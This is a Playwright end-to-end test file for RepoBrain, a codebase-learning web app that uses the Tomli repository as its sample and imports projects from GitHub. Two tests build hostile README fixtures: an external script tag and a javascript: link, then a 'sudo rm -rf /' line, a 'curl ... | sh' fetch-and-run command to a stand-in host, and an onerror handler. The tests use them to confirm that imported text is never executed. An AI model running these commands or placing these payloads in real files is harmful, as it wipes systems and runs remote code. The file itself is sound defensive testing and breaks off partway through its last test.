import { chromium, expect, test } from '@playwright/test'
import { createHash } from 'node:crypto'
import { mkdtemp, rm } from 'node:fs/promises'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import bundle from '../pages-data/snapshot.json' with { type: 'json' }
import sampleDocs from '../pages-data/tomli-documentation.json' with { type: 'json' }

test('opens Tomli installation evidence offline from Learn and restores navigation', async ({ page, baseURL }) => {
  await page.setViewportSize({ width: 390, height: 844 })
  const origin = new URL(baseURL!).origin
  const remote: string[] = []
  page.on('request', request => { if (new URL(request.url()).origin !== origin) remote.push(request.url()) })
  await page.goto('./#/snapshots/' + bundle.snapshot.snapshot_id + '/learn?folder=src')
  const jump = page.getByRole('link', { name: 'Jump to Getting Started' })
  await jump.focus()
  await page.keyboard.press('Enter')
  const guide = page.getByRole('region', { name: 'Getting Started' })
  await expect(guide.getByRole('heading', { level: 2 })).toBeFocused()
  await expect(guide.getByRole('link', { name: 'README.md:51', exact: true })).toHaveAttribute('href',
    'https://github.com/hukkin/tomli/blob/' + bundle.snapshot.commit_sha + '/README.md#L51')
  await expect(guide.getByText(/Contribution guidance was not established/)).toBeVisible()
  await expect(guide.getByText('pip install tomli', { exact: true })).toHaveCount(0)
  await page.goBack()
  await expect(page).toHaveURL(/\?folder=src$/)
  await page.goForward()
  await page.reload()
  await expect(guide.getByRole('heading', { level: 2 })).toBeFocused()
  await expect(page).toHaveURL(/\?folder=src#getting-started$/)
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
  expect(remote).toEqual([])
})

test('keeps the committed checkbox state while an IndexedDB write is pending', async ({ page }) => {
  await page.goto('./#/snapshots/' + bundle.snapshot.snapshot_id + '/learn')
  const roadmap = page.getByRole('region', { name: 'Learning roadmap' })
  const first = roadmap.getByRole('checkbox', { name: /documented project purpose/ })
  const second = roadmap.getByRole('checkbox', { name: /saved folders and languages/ })
  await expect(first).toBeEnabled()
  await page.evaluate(() => new Promise<void>((resolve, reject) => {
    const open = indexedDB.open('repobrain-browser')
    open.onerror = () => reject(open.error)
    open.onsuccess = () => {
      const db = open.result
      const transaction = db.transaction('learning-progress', 'readwrite')
      const store = transaction.objectStore('learning-progress')
      let locked = true
      window.addEventListener('release-roadmap-test-lock', () => { locked = false }, { once: true })
      function keepAlive() {
        if (locked) store.get('test-lock').onsuccess = keepAlive
      }
      transaction.oncomplete = () => db.close()
      store.get('test-lock').onsuccess = () => { keepAlive(); resolve() }
    }
  }))
  await first.focus()
  await page.keyboard.press('Space')
  await expect(roadmap.getByRole('status')).toContainText('Saving progress')
  await expect(first).not.toBeChecked()
  await expect(second).toBeDisabled()
  await second.dispatchEvent('click')
  await expect(second).not.toBeChecked()
  await page.evaluate(() => window.dispatchEvent(new Event('release-roadmap-test-lock')))
  await expect(first).toBeChecked({ timeout: 6000 })
  await expect(first).toBeFocused()
  await second.click()
  await expect(second).toBeChecked()
  await page.reload()
  await expect(first).toBeChecked()
  await expect(second).toBeChecked()
})

test('resumes Tomli learning with explicit keyboard-controlled progress', async ({ page }) => {
  await page.setViewportSize({ width: 390, height: 844 })
  const base = './#/snapshots/' + bundle.snapshot.snapshot_id + '/learn'
  await page.goto(base)
  const roadmap = page.getByRole('region', { name: 'Learning roadmap' })
  const purpose = roadmap.getByRole('checkbox', { name: /documented project purpose/ })
  await roadmap.getByRole('link', { name: 'Resume learning' }).click()
  await expect(page.getByRole('heading', { name: 'Project overview', exact: true })).toBeFocused()
  await expect(purpose).not.toBeChecked()
  await purpose.focus()
  await page.keyboard.press('Space')
  await expect(purpose).toBeChecked()
  await page.reload()
  await expect(purpose).toBeChecked()
  await roadmap.getByRole('link', { name: 'Resume learning' }).click()
  await expect(page.getByRole('heading', { name: 'Repository structure', exact: true })).toBeFocused()
  await page.goBack()
  await expect(purpose).toBeChecked()
  await purpose.click()
  await expect(purpose).not.toBeChecked()
  await purpose.click()
  await expect(purpose).toBeChecked()
  page.once('dialog', dialog => dialog.dismiss())
  await roadmap.getByRole('button', { name: 'Reset progress' }).click()
  await expect(purpose).toBeChecked()
  page.once('dialog', dialog => dialog.accept())
  await roadmap.getByRole('button', { name: 'Reset progress' }).click()
  await expect(purpose).not.toBeChecked()
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
})

test('keeps the Tomli roadmap usable when progress storage is blocked', async ({ page }) => {
  await page.addInitScript(() => {
    Object.defineProperty(indexedDB, 'open', { value: () => { throw new DOMException('Disabled', 'SecurityError') } })
  })
  await page.goto('./#/snapshots/' + bundle.snapshot.snapshot_id + '/learn')
  const roadmap = page.getByRole('region', { name: 'Learning roadmap' })
  await expect(roadmap.getByRole('alert')).toContainText('Saved progress could not be opened')
  await expect(roadmap.getByRole('checkbox').first()).toBeDisabled()
  await expect(roadmap.getByRole('link', { name: 'Resume learning' })).toBeVisible()
})

test('adds the progress store to a version-one database and restores it after Chrome restarts', async ({ baseURL }) => {
  const directory = await mkdtemp(join(tmpdir(), 'repobrain-roadmap-'))
  const channel = process.env.REPOBRAIN_E2E_CHANNEL
  const origin = new URL(baseURL!)
  const learn = new URL('./#/snapshots/' + bundle.snapshot.snapshot_id + '/learn', origin).href
  let context = await chromium.launchPersistentContext(directory, { channel })
  try {
    const first = context.pages()[0]
    await first.goto(new URL('TOMLI-LICENSE.txt', origin).href)
    await first.evaluate(() => new Promise<void>((resolve, reject) => {
      const request = indexedDB.open('repobrain-browser', 1)
      request.onupgradeneeded = () => request.result.createObjectStore('snapshots', { keyPath: 'key' })
      request.onerror = () => reject(request.error)
      request.onsuccess = () => { request.result.close(); resolve() }
    }))
    const blocker = await context.newPage()
    await blocker.goto(new URL('TOMLI-LICENSE.txt', origin).href)
    await blocker.evaluate(() => new Promise<void>((resolve, reject) => {
      const request = indexedDB.open('repobrain-browser', 1)
      request.onerror = () => reject(request.error)
      request.onsuccess = () => {
        Object.defineProperty(window, 'roadmapUpgradeBlocker', { value: request.result })
        resolve()
      }
    }))
    await first.goto(learn)
    const step = first.getByRole('checkbox', { name: /documented project purpose/ })
    await expect(first.getByRole('alert')).toContainText('Saved progress could not be opened')
    await expect(step).toBeDisabled()
    await blocker.close()
    await first.evaluate(() => new Promise<void>((resolve, reject) => {
      const open = indexedDB.open('repobrain-browser')
      open.onerror = () => reject(open.error)
      open.onsuccess = () => { open.result.close(); resolve() }
    }))
    await first.getByRole('button', { name: 'Retry opening progress' }).click()
    await step.click()
    await expect(step).toBeChecked()
    await context.close()
    context = await chromium.launchPersistentContext(directory, { channel })
    const second = context.pages()[0]
    await second.goto(learn)
    const restored = second.getByRole('checkbox', { name: /documented project purpose/ })
    await expect(restored).toBeChecked()
    await second.evaluate(() => new Promise<void>((resolve, reject) => {
      const open = indexedDB.open('repobrain-browser')
      open.onerror = () => reject(open.error)
      open.onsuccess = () => {
        const db = open.result
        const write = db.transaction('learning-progress', 'readwrite')
        write.oncomplete = () => { db.close(); resolve() }
        write.onabort = () => { db.close(); reject(write.error) }
        const read = write.objectStore('learning-progress').openCursor()
        read.onsuccess = () => {
          if (!read.result) { write.abort(); return }
          read.result.update({ snapshotId: 'different-snapshot', completed: ['purpose'] })
        }
      }
    }))
    await second.reload()
    await expect(restored).not.toBeChecked()
  } finally {
    await context.close()
    await rm(directory, { recursive: true, force: true })
  }
})

test('explains unavailable Learn selections and suppresses invalid Source return links', async ({ page }) => {
  const base = './#/snapshots/' + bundle.snapshot.snapshot_id
  for (const [query, kind] of [['folder=missing', 'folder'], ['file=..%2Fmissing.py', 'file']]) {
    await page.goto(base + '/learn?' + query)
    await expect(page.getByRole('status').filter({ hasText: 'The requested ' + kind + ' is unavailable' })).toBeVisible()
    await expect(page.getByRole('heading', { name: 'Repository root', exact: true })).toBeVisible()
  }
  await page.goto(base + '/source?path=src%2Ftomli%2F_parser.py&line=13&mode=learn&learn-file=missing.py')
  await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('from ._re import')
  await expect(page.getByRole('link', { name: 'Back to file connections in Learn' })).toHaveCount(0)
})

for (const problem of ['missing', 'invalid', 'wrong commit', 'bad hash'] as const) {
  test('keeps Tomli source usable when bundled documentation is ' + problem, async ({ page }) => {
    await page.route(/\/assets\/tomli-documentation-[^/]+\.js$/, route => {
      if (problem === 'missing') return route.fulfill({ status: 404 })
      const data = structuredClone(sampleDocs)
      if (problem === 'wrong commit') data.commitSha = '0'.repeat(40)
      if (problem === 'invalid') data.files['README.md'].sha256 = 'invalid'
      if (problem === 'bad hash') data.files['README.md'].text = 'This is unverified sample content.'
      return route.fulfill({ contentType: 'text/javascript', body: 'export default ' + JSON.stringify(data) })
    })
    await page.goto('./')
    await page.getByRole('link', { name: 'Explore a sample project', exact: true }).first().click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    await expect(page.getByText('The prepared Tomli documentation could not be loaded or verified.')).toBeVisible()
    await expect(page.getByText('Not established from available documentation')).toHaveCount(0)
    await expect(page.getByRole('link', { name: 'src/tomli/_parser.py:703' })).toBeVisible()
    await page.getByRole('navigation', { name: 'Repository modes' }).getByRole('link', { name: 'Analyse' }).click()
    await expect(page.getByRole('heading', { name: 'Analyse hukkin/tomli' })).toBeVisible()
  })
}

test('approved source hashes and exported graph agree with the pinned snapshot', () => {
  expect(bundle.snapshot.repository).toBe('hukkin/tomli')
  expect(bundle.snapshot.commit_sha).toBe('43a86ade8b795c6ef9b4ec53372a607cd1ed426f')
  expect(sampleDocs.commitSha).toBe(bundle.snapshot.commit_sha)
  for (const [path, expected] of Object.entries({
    'README.md': '753d58457234c913ab9bdeac8f232e4d71bb1a02',
    'pyproject.toml': '224bc72d7ef4a358dae6996d2cc9aa2dec0f7ab7',
  })) {
    const file = sampleDocs.files[path as keyof typeof sampleDocs.files]
    expect(createHash('sha256').update(file.text).digest('hex')).toBe(file.sha256)
    expect(createHash('sha1').update('blob ' + Buffer.byteLength(file.text) + '\0').update(file.text).digest('hex')).toBe(expected)
  }
  expect(bundle.nodes).toHaveLength(bundle.summary.node_count)
  expect(bundle.edges).toHaveLength(bundle.summary.edge_count)
  const nodes = new Set(bundle.nodes.map((node) => node.id))
  for (const edge of bundle.edges) {
    expect(edge.snapshot_id).toBe(bundle.snapshot.snapshot_id)
    expect(nodes.has(edge.source_id) && nodes.has(edge.target_id)).toBe(true)
  }
  for (const file of Object.values(bundle.files)) {
    expect(createHash('sha256').update(file.text, 'utf8').digest('hex')).toBe(file.sha256)
  }
})

test('search, source and graph work from a project subpath without API requests', async ({ page, baseURL }) => {
  const origin = new URL(baseURL ?? 'http://127.0.0.1:4190').origin
  const external: string[] = []
  page.on('request', (request) => {
    const url = new URL(request.url())
    if (url.origin !== origin || url.pathname.includes('/api/')) external.push(url.pathname)
  })
  await page.goto('./')
  await expect(page.getByRole('heading', { level: 1 })).toHaveText('Understand unfamiliar codebases, faster.')
  const skip = page.getByRole('button', { name: 'Skip to content' })
  await skip.focus()
  await page.keyboard.press('Enter')
  await expect(page.getByRole('main')).toBeFocused()
  await expect(page.getByRole('link', { name: 'View GitHub' })).toHaveAttribute('href', 'https://github.com/omikagupta/RepoBrain')
  const preview = page.getByRole('region', { name: 'Interactive Tomli preview' })
  await expect(preview).toContainText('def parse_value')
  await page.getByRole('button', { name: 'How it works', exact: true }).click()
  await expect(page.locator('#product-workflow')).toBeFocused()
  const trace = preview.getByRole('button', { name: 'Connections' })
  await trace.click()
  await expect(trace).toHaveAttribute('aria-pressed', 'true')
  await expect(preview.getByRole('link', { name: 'Explore the graph' })).toBeVisible()
  const parser = bundle.nodes.find(node => node.kind === 'module' && node.path === 'src/tomli/_parser.py')!
  const statements = new Map<string, number>()
  for (const edge of bundle.edges.filter(edge => edge.source_id === parser.id && edge.relationship === 'IMPORTS')) {
    const target = bundle.nodes.find(node => node.id === edge.target_id)!
    if (edge.line != null) statements.set(target.path + ' Import on line ' + edge.line, edge.line)
  }
  for (const [label, line] of statements) {
    await expect(preview.getByRole('link', { name: label, exact: true })).toHaveAttribute(
      'href', new RegExp('path=src%2Ftomli%2F_parser.py&line=' + line + '$'))
  }
  await preview.getByRole('button', { name: 'Search', exact: true }).click()
  await expect(preview.getByRole('link', { name: /_parser.py/ }).first()).toBeVisible()
  await preview.getByLabel('Search the sample').fill('nonexistent_preview_symbol')
  await preview.getByRole('button', { name: 'Find in Tomli', exact: true }).click()
  await expect(preview.getByText(/No matching source/)).toBeVisible()
  await page.getByRole('link', { name: 'Explore a sample project' }).click()
  await expect(page.getByText(/Public interactive demo/)).toBeVisible()
  await expect(page.getByRole('heading', { name: 'hukkin/tomli' })).toBeVisible()
  await page.getByRole('link', { name: 'Skip to content' }).focus()
  await page.keyboard.press('Enter')
  await expect(page.getByRole('main')).toBeFocused()
  await expect(page.getByRole('heading', { name: 'hukkin/tomli' })).toBeVisible()
  if (process.env.REPOBRAIN_SCREENSHOTS) await page.screenshot({ path: test.info().outputPath('workspace-overview.png') })
  await expect(page.getByRole('link', { name: 'AI answers' })).toHaveCount(0)
  await page.getByRole('link', { name: 'Read the parser' }).click()
  await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('def parse_value')
  await page.getByRole('button', { name: 'src/tomli/_re.py', exact: true }).click()
  await expect(page.getByLabel('Exact file path')).toHaveValue('src/tomli/_re.py')
  await page.goBack()
  await expect(page.getByLabel('Exact file path')).toHaveValue('src/tomli/_parser.py')
  await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('def parse_value')
  await page.getByRole('link', { name: 'See this file in the graph' }).click()
  await expect(page.getByLabel('Exact file path')).toHaveValue('src/tomli/_parser.py')
  await page.getByRole('link', { name: 'Overview', exact: true }).click()
  await page.getByRole('link', { name: 'Search for parse_value' }).click()
  await expect(page.getByLabel('Search query')).toHaveValue('parse_value')
  await page.getByRole('button', { name: 'Search', exact: true }).click()
  await expect(page.getByRole('region', { name: 'Search results' })).toContainText('_parser.py')
  if (process.env.REPOBRAIN_SCREENSHOTS) await page.screenshot({ path: test.info().outputPath('code-search.png') })
  await page.getByRole('link', { name: 'Open in source explorer' }).click()
  const evidence = page.getByRole('region', { name: 'Evidence inspector' })
  await expect(evidence).toContainText('parse_value')
  await expect(evidence.getByRole('link', { name: 'GitHub' })).toHaveAttribute('href', new RegExp(bundle.snapshot.commit_sha))
  await page.reload()
  await expect(evidence).toBeVisible()
  await page.setViewportSize({ width: 390, height: 844 })
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
  if (process.env.REPOBRAIN_SCREENSHOTS) await page.screenshot({ path: test.info().outputPath('mobile-source.png') })
  await page.getByRole('button', { name: 'Use dark theme' }).click()
  await page.getByRole('link', { name: 'Dependency graph' }).click()
  await page.getByLabel('Exact file path').fill('src/tomli/_parser.py')
  await page.getByLabel('Node kind').selectOption('module')
  await page.getByRole('button', { name: 'Apply filters' }).click()
  await page.getByRole('button', { name: /tomli\._parser.*_parser\.py/ }).click()
  await page.getByText(/Text view/).click()
  await expect(page.locator('.text-graph').getByText('CONTAINS →', { exact: true }).first()).toBeVisible()
  if (process.env.REPOBRAIN_SCREENSHOTS) await page.screenshot({ path: test.info().outputPath('mobile-dependency-graph.png') })
  await page.getByRole('link', { name: 'Research & evaluation' }).click()
  await expect(page.getByRole('table')).toBeVisible()
  await page.getByRole('link', { name: 'Back to landing page' }).click()
  await expect(page.getByRole('link', { name: 'Explore a sample project' })).toBeVisible()
  await expect(page.getByRole('button', { name: 'Use light theme' })).toBeVisible()
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
  expect(external).toEqual([])
})

test.describe('browser GitHub import', () => {
  const sha = 'a'.repeat(40)
  const revisions = Array.from({ length: 6 }, (_, index) => (index + 1).toString(16).repeat(40))
  const treeSha = 'b'.repeat(40)
  const base = 'https://api.github.com/repos/example/python-project'
  const raw = 'https://raw.githubusercontent.com/example/python-project/' + sha
  // Shares the supported subset of the backend Python graph fixtures:
  // local imports, ambiguous roots, syntax errors, and a decorated async method.
  const files = {
    'read.py': 'import peer\nimport dupe\nimport missing\nfrom peer import helper\n',
    'peer.py': 'import read\nclass Worker:\n    @decorator\n    async def run(self):\n        return 42\n\ndef helper(): pass\n',
    'bad.py': 'def broken(:\n',
    'dupe.py': '',
    'src/dupe.py': '',
    'pkg/__init__.py': '',
    'pkg/main.py': 'from . import tools\n',
    'import_cases.py': 'import pkg.tools\nfrom pkg import tools\nfrom pkg.tools import parse_value\nimport plain.child\nimport namespace.child\nimport clash.child\nfrom bound import child\nimport misleading.name\n',
    'plain.py': '',
    'plain/child.py': '',
    'namespace/child.py': '',
    'clash/__init__.py': '',
    'src/clash/__init__.py': '',
    'clash/child.py': '',
    'bound/__init__.py': 'child = 42\n',
    'bound/child.py': '',
    'misleading.name.py': '',
    'pkg/tools.py': 'def parse_value():\n    return 42\n',
  }
  function entry(path: string, body: string | Buffer) {
    const size = Buffer.byteLength(body)
    return { path, type: 'blob', mode: '100644', size,
      sha: createHash('sha1').update('blob ' + size + '\0').update(body).digest('hex') }
  }
  const binary = Buffer.from([0, 65])
  const license = { path: 'LICENSE', sha: createHash('sha1').update('blob 3\0MIT').digest('hex'), type: 'blob', mode: '100644' }
  const entries = [
    license,
    ...Object.entries(files).map(([path, body]) => entry(path, body)),
    entry('binary.py', binary),
    { path: 'link.py', type: 'blob', mode: '120000' },
    { path: 'vendor', type: 'commit', mode: '160000' },
    { path: 'oversized.py', type: 'blob', mode: '100644', size: 131073 },
  ]

  test.beforeEach(async ({ page }) => {
    await page.route('https://api.github.com/**', async (route) => {
      const url = route.request().url()
      if (url === base) await route.fulfill({ json: { private: false, full_name: 'example/python-project', default_branch: 'main' } })
      else if (url.startsWith(base + '/commits/')) {
        const ref = url.split('/').at(-1)
        if (ref === 'main' || ref === sha || revisions.includes(ref ?? '')) {
          await route.fulfill({ json: { sha: ref === 'main' ? sha : ref, commit: { tree: { sha: treeSha } } } })
        } else await route.abort()
      }
      else if (url === base + '/git/trees/' + treeSha + '?recursive=1') await route.fulfill({ json: { truncated: false, tree: entries } })
      else if ([sha, ...revisions].some(ref => url === base + '/license?ref=' + ref)) await route.fulfill({ json: {
        path: license.path, sha: license.sha, encoding: 'base64', content: 'TUlU', license: { spdx_id: 'MIT' },
      } })
      else await route.abort()
    })
    await page.route('https://raw.githubusercontent.com/**', async (route) => {
      const url = route.request().url()
      const prefix = [sha, ...revisions].map(ref => 'https://raw.githubusercontent.com/example/python-project/' + ref)
        .find(value => url.startsWith(value + '/'))
      const file = Object.entries(files).find(([path]) => url === prefix + '/' + path)
      if (file) await route.fulfill({ body: file[1], contentType: 'text/plain' })
      else if (url === prefix + '/binary.py') await route.fulfill({ body: binary })
      else await route.abort()
    })
    await page.goto('./')
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
  })

  test('pins and shows partial coverage, then searches and reads imported source', async ({ page }) => {
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('heading', { name: 'Partial repository coverage' })).toBeVisible()
    await page.getByText('Import size and license', { exact: true }).click()
    await expect(page.getByText('Symlinks and submodules · 2')).toBeVisible()
    await expect(page.getByText('File size limit · 1')).toBeVisible()
    await expect(page.getByText('Non-UTF-8, binary or Git LFS files · 1')).toBeVisible()
    await expect(page.getByRole('link', { name: 'Pinned license file' })).toHaveAttribute('href', new RegExp(sha))
    await expect(page.getByRole('link', { name: 'See connections' })).toBeVisible()
    await page.reload()
    await expect(page.getByRole('link', { name: 'See connections' })).toBeVisible()
    await page.getByRole('link', { name: 'Code search', exact: true }).click()
    await page.getByLabel('Search query').fill('parse_value return')
    await page.getByRole('button', { name: 'Search', exact: true }).click()
    await page.getByRole('link', { name: 'Open in source explorer' }).click()
    await expect(page.getByRole('button', { name: 'pkg/tools.py' })).toBeVisible()
    await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('return 42')
  })

  test('guides a first-time reader from coverage through pinned code, a connection and keyword search', async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    const coverage = page.getByRole('region', { name: 'Partial repository coverage' })
    await expect(coverage).toContainText('18 retained source files')
    await expect(coverage).toContainText('Python (18)')
    const guide = page.getByRole('region', { name: 'Understand this repository' })
    await guide.getByText('Why these starting files?', { exact: true }).click()
    await expect(guide.getByRole('link', { name: 'peer.py:2', exact: true })).toBeVisible()
    await expect(guide).toContainText('It points to 1 other saved file.')
    const read = guide.getByRole('link', { name: 'Start reading' })
    await read.focus()
    await expect(read).toBeFocused()
    await page.keyboard.press('Enter')
    const evidence = page.getByRole('region', { name: 'Evidence inspector' })
    await expect(evidence).toContainText('class Worker:')
    await expect(evidence.getByRole('link', { name: 'GitHub' })).toHaveAttribute('href', new RegExp(sha + '/peer\\.py#L2'))
    await page.getByRole('link', { name: 'Overview', exact: true }).click()
    await guide.getByRole('link', { name: 'See connections' }).click()
    const inspector = page.getByRole('region', { name: 'Selected node inspector' })
    await expect(inspector).toContainText('peer.py')
    await inspector.getByRole('link', { name: 'peer.py:1', exact: true }).click()
    await expect(evidence).toContainText('import read')
    await page.getByRole('link', { name: 'Overview', exact: true }).click()
    await guide.getByRole('link', { name: 'Find code' }).click()
    await page.getByLabel('Search query').fill('parse_value')
    await page.getByRole('button', { name: 'Search', exact: true }).click()
    await expect(page.getByRole('region', { name: 'Search results' })).toContainText('pkg/tools.py')
    await page.getByRole('link', { name: 'Overview', exact: true }).click()
    await page.reload()
    await expect(guide.getByRole('link', { name: 'Start reading' })).toHaveAttribute('href', /path=peer.py&line=2/)
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
  })

  test('switches Learn and Analyse on one stored snapshot and deletes it from My repositories', async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    const learn = page.getByRole('link', { name: 'Learn this repository' })
    await learn.focus()
    await page.keyboard.press('Enter')
    await expect(page.getByRole('heading', { name: 'Learn example/python-project' })).toBeVisible()
    await expect(page.getByText('Not established from available documentation')).toBeVisible()
    const learnUrl = page.url()
    const roadmap = page.getByRole('region', { name: 'Learning roadmap' })
    const structureStep = roadmap.getByRole('checkbox', { name: /saved folders and languages/ })
    await structureStep.click()
    await expect(structureStep).toBeChecked()
    const githubRequests: string[] = []
    page.on('request', request => {
      if (['api.github.com', 'raw.githubusercontent.com'].includes(new URL(request.url()).hostname))
        githubRequests.push(request.url())
    })
    const switcher = page.getByRole('navigation', { name: 'Repository modes' })
    await expect(switcher.getByRole('link', { name: 'Learn', exact: true })).toHaveAttribute('aria-current', 'true')
    await page.getByRole('link', { name: 'peer.py:2' }).click()
    await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('class Worker:')
    await expect(switcher.getByRole('link', { name: 'Learn', exact: true })).toHaveAttribute('aria-current', 'true')
    await page.goBack()
    await expect(page).toHaveURL(learnUrl)
    await page.goForward()
    await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('class Worker:')
    await switcher.getByRole('link', { name: 'Analyse', exact: true }).click()
    await expect(page).toHaveURL(learnUrl.replace(/\/learn$/, '/analyse'))
    await page.reload()
    await expect(page.getByRole('heading', { name: 'Analyse example/python-project' })).toBeVisible()
    await switcher.getByRole('link', { name: 'Learn', exact: true }).click()
    await expect(structureStep).toBeChecked()
    await switcher.getByRole('link', { name: 'Analyse', exact: true }).click()
    const tools = page.getByRole('region', { name: 'Analysis tools' })
    await page.getByRole('link', { name: /Review import diagnostics/ }).click()
    await expect(switcher.getByRole('link', { name: 'Analyse', exact: true })).toHaveAttribute('aria-current', 'true')
    await page.goBack()
    await tools.getByRole('link', { name: /Dependency graph/ }).click()
    await expect(page.getByRole('heading', { name: 'Dependency graph' })).toBeVisible()
    await expect(switcher.getByRole('link', { name: 'Analyse', exact: true })).toHaveAttribute('aria-current', 'true')
    await switcher.getByRole('link', { name: 'Analyse', exact: true }).click()
    await tools.getByRole('link', { name: /Code search/ }).click()
    await page.getByLabel('Search query').fill('parse_value')
    await page.getByRole('button', { name: 'Search', exact: true }).click()
    await expect(page.getByRole('region', { name: 'Search results' })).toContainText('pkg/tools.py')
    await expect(switcher.getByRole('link', { name: 'Analyse', exact: true })).toHaveAttribute('aria-current', 'true')
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
    await page.getByRole('link', { name: 'My repositories', exact: true }).click()
    await expect(page.getByRole('link', { name: /example\/python-project/ })).toHaveCount(1)
    expect(githubRequests).toEqual([])
    page.once('dialog', dialog => dialog.accept())
    await page.getByRole('button', { name: 'Delete example/python-project' }).click()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
    const orphanCount = await page.evaluate(() => new Promise<number>((resolve, reject) => {
      const open = indexedDB.open('repobrain-browser')
      open.onerror = () => reject(open.error)
      open.onsuccess = () => {
        const db = open.result
        const count = db.transaction('learning-progress').objectStore('learning-progress').count()
        count.onsuccess = () => { db.close(); resolve(count.result) }
        count.onerror = () => { db.close(); reject(count.error) }
      }
    }))
    expect(orphanCount).toBe(0)
    await page.reload()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
    await page.goto(learnUrl)
    await expect(page.getByText(/This snapshot is not available in the demo/)).toBeVisible()
    await expect(page.getByRole('heading', { name: /Learn .*tomli/i })).toHaveCount(0)
    await page.getByRole('link', { name: 'Help', exact: true }).click()
    await expect(page.getByRole('heading', { name: 'Help', exact: true })).toBeVisible()
    await page.getByRole('link', { name: 'Import a GitHub repository', exact: true }).last().click()
    await expect(page.getByLabel('Public GitHub repository URL')).toBeVisible()
    await page.getByRole('link', { name: 'My repositories', exact: true }).click()
    await page.getByRole('link', { name: 'Open Tomli' }).click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    await expect(page.getByRole('heading', { name: 'Learn hukkin/tomli' })).toBeVisible()
    await expect(page.getByText("A lil' TOML parser", { exact: true }).first()).toBeVisible()
    await expect(page.getByText('[build-system].build-backend = flit_core.buildapi')).toBeVisible()
  })

  test('shows bounded pinned documentation as evidence and never activates its links', async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 })
    const readme = '# Project\n\nThis project is a tool for reading example files.\n\n' +
      '## Repository structure\n- `pkg/` — Contains the implementation used in these examples.\n\n' +
      '<script src="https://example.invalid/script.js"></script>\n[malicious](javascript:document.title="unsafe")'
    const manifest = '{"dependencies":{"react":"^19"},"devDependencies":{"vite":"^7"}}'
    const requestPaths: string[] = []
    await page.route(base + '/git/trees/' + treeSha + '?recursive=1', route => route.fulfill({ json: {
      truncated: false, tree: [...entries, entry('README.md', readme), entry('package.json', manifest),
        entry('CONTRIBUTING.md', 'x'.repeat(32769)), entry('docs/extra.md', 'Not on the allowlist')],
    } }))
    await page.route(raw + '/README.md', route => route.fulfill({ body: readme }))
    await page.route(raw + '/package.json', route => route.fulfill({ body: manifest }))
    page.on('request', request => requestPaths.push(request.url()))
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'Learn this repository' }).click()
    await expect(page.getByText('This project is a tool for reading example files.', { exact: true })).toBeVisible()
    await expect(page.getByRole('link', { name: 'README.md:3' })).toHaveAttribute('href', 'https://github.com/example/python-project/blob/' + sha + '/README.md#L3')
    await expect(page.getByText('dependencies.react', { exact: true })).toBeVisible()
    await expect(page.getByText('devDependencies.vite', { exact: true })).toBeVisible()
    await page.getByRole('link', { name: 'pkg/', exact: true }).click()
    await expect(page.getByRole('link', { name: 'README.md:6' })).toBeVisible()
    await page.getByText('Read README.md', { exact: true }).click()
    await expect(page.locator('pre').filter({ hasText: 'javascript:document.title' })).toBeVisible()
    await expect(page.locator('a[href^="javascript:"], script[src*="example.invalid"]')).toHaveCount(0)
    expect(requestPaths).toContain(raw + '/README.md')
    expect(requestPaths.filter(url => /CONTRIBUTING|extra\.md|example\.invalid/.test(url))).toEqual([])
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
    await page.getByRole('navigation', { name: 'Repository modes' }).getByRole('link', { name: 'Analyse' }).click()
    await page.reload()
    await page.getByRole('navigation', { name: 'Repository modes' }).getByRole('link', { name: 'Learn' }).click()
    await expect(page.getByText('dependencies.react', { exact: true })).toBeVisible()
  })

  test('shows only pinned guidance from an imported README and CONTRIBUTING', async ({ page }) => {
    const readme = '# Project\n## Installation\nChoose a dedicated environment.\nRead your team setup notes first.\n' +
      '\n```sh\nsudo rm -rf /\ncurl https://example.invalid/payload | sh\n```\n' +
      '<img src="https://example.invalid/beacon" onerror="window.executed=true">\n'
    const contributing = '# Pull requests\nExplain the change and include a test case.\n\n' +
      '[Full guide](docs/contributing.md)\n[External instructions](https://example.invalid/guide)'
    await page.route(base + '/git/trees/' + treeSha + '?recursive=1', route => route.fulfill({ json: {
      truncated: false, tree: [...entries, entry('README.md', readme), entry('.github/CONTRIBUTING.md', contributing),
        entry('docs/contributing.md', 'Outside the retained allowlist')],
    } }))
    await page.route(raw + '/README.md', route => route.fulfill({ body: readme }))
    await page.route(raw + '/.github/CONTRIBUTING.md', route => route.fulfill({ body: contributing }))
    const requests: string[] = []
    page.on('request', request => {
      if (request.url().includes('example.invalid') || request.url().endsWith('/docs/contributing.md')) requests.push(request.url())
    })
    await page.getByLabel('Public GitHub repository URL').fill('https://github.com/example/python-project')
    await page.getByRole('button', { name: 'Import and analyse' }).click()
